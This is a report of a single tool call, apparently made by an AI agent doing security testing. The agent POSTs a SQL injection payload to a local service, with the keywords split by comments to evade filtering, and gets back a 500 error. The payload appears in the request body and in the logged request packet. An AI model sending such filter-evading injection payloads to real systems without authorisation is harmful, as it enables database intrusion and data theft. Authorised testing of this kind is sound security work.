# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EQbzU7X3Qw7xoizc1ZaKoAtaTf

## Parameters

Parameter generation took **8.87s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:8000/jobs",
    "method": "POST",
    "content-type": "application/json",
    "show-request": "yes",
    "timeout": 10,
    "redirect-times": 3
  }
}
<|TOOL_PARAM_body_p0CRD|>
{"job_type": "' UNI/**/ON SEL/**/ECT 1-- "}
<|TOOL_PARAM_body_END_p0CRD|>
``````````

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "'' UNI/**/ON SEL/**/ECT 1-- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (269 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 43

{"job_type": "' UNI/**/ON SEL/**/ECT 1-- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 149ns, connect: 352.089µs, server: 4.068717ms, total: 4.620961ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:269] saved to /home/djx/yakit-projects/temp/http-request-1288367625.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-883514105.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 30 May 2026 04:06:55 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
